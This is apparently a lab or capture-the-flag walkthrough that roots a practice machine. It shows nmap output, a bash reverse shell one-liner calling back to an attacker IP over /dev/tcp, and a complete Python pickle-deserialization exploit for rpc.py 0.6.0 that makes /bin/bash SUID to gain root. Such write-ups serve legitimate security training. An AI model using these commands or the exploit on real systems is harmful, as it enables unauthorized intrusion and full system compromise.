## Initial Foothold

Port scan `192.168.187.210`
```
┌──(kali㉿kali)-[~/offsec/pc]
└─$ nmap -sVC -p- -v -T4 -sT --open 192.168.187.210
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-02 00:54 -0500
Host is up (0.018s latency).
Not shown: 65532 closed tcp ports (conn-refused)
PORT      STATE SERVICE  VERSION
22/tcp    open  ssh      OpenSSH 8.2p1 Ubuntu 4ubuntu0.9 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 62:36:1a:5c:d3:e3:7b:e1:70:f8:a3:b3:1c:4c:24:38 (RSA)
|   256 ee:25:fc:23:66:05:c0:c1:ec:47:c6:bb:00:c7:4f:53 (ECDSA)
|_  256 83:5c:51:ac:32:e5:3a:21:7c:f6:c2:cd:93:68:58:d8 (ED25519)
8000/tcp  open  http-alt ttyd/1.7.3-a2312cb (libwebsockets/3.2.0)
|_http-server-header: ttyd/1.7.3-a2312cb (libwebsockets/3.2.0)
|_http-title: ttyd - Terminal
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
65432/tcp open  http     Uvicorn
| http-methods: 
|_  Supported Methods: POST
|_http-title: Site doesn't have a title (text/plain; charset=utf-8).
|_http-server-header: uvicorn
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```
Ports
- 8000 (web) - Terminal. Just throw reverse shell back to port 65432 and get shell as user
```
/bin/sh -i >& /dev/tcp/192.168.45.205/65432 0>&1
```


## Privesc
- `sudo -l` - Cant
- Check SUID - Nothing 
- Check capabilities - Nothing

From linpeas.sh, root is running a strange process called rpc.py.
```
root         850  0.0  0.1  81960  3656 ?        Ssl  05:48   0:00 /usr/sbin/irqbalance --foreground
root         851  0.0  0.6  29668 13780 ?        Ss   05:48   0:00 /usr/bin/python3 /usr/bin/networkd-dispatcher --run-startup-triggers
root         852  0.0  0.2 232728  5608 ?        Ssl  05:48   0:00 /usr/lib/policykit-1/polkitd --no-debug
syslog       855  0.0  0.2 224492  5104 ?        Ssl  05:48   0:00 /usr/sbin/rsyslogd -n -iNONE
root         862  0.0  0.9  31288 18676 ?        Ss   05:48   0:00 /usr/bin/python3 /usr/bin/supervisord -n -c /etc/supervisor/supervisord.conf
root        1054  0.1  1.0  32208 21184 ?        S    05:48   0:01  _ python3 /opt/rpc.py
```

It is unusual because it is located at `/opt`. `/opt` is intended to hold additional (optional) software and packages that are not part of the default installation.

From exploit.db,  we find `rpc.py 0.6.0 - Unauthenticated Remote Code Execution (RCE)` and also from earlier nmap scan we see that port 65432 is open.

```
import requests
import pickle

# Unauthenticated RCE 0-day for https://github.com/abersheeran/rpc.py

HOST = "192.168.187.210:65432"

URL = f"http://{HOST}/sayhi"

HEADERS = {
    "serializer": "pickle"
}


def generate_payload(cmd):

    class PickleRce(object):
        def __reduce__(self):
            import os
            return os.system, (cmd,)

    payload = pickle.dumps(PickleRce())

    print(payload)

    return payload


def exec_command(cmd):

    payload = generate_payload(cmd)

    requests.post(url=URL, data=payload, headers=HEADERS)


def main():
    exec_command('chmod u+s /bin/bash')
    # exec_command('uname -a')


if __name__ == "__main__":
    main()
```

We change to host to our target machine and change the exec_command to add bits to /bin/bash.
Go back to user terminal and execute the below command to get root.
```
bash -p
```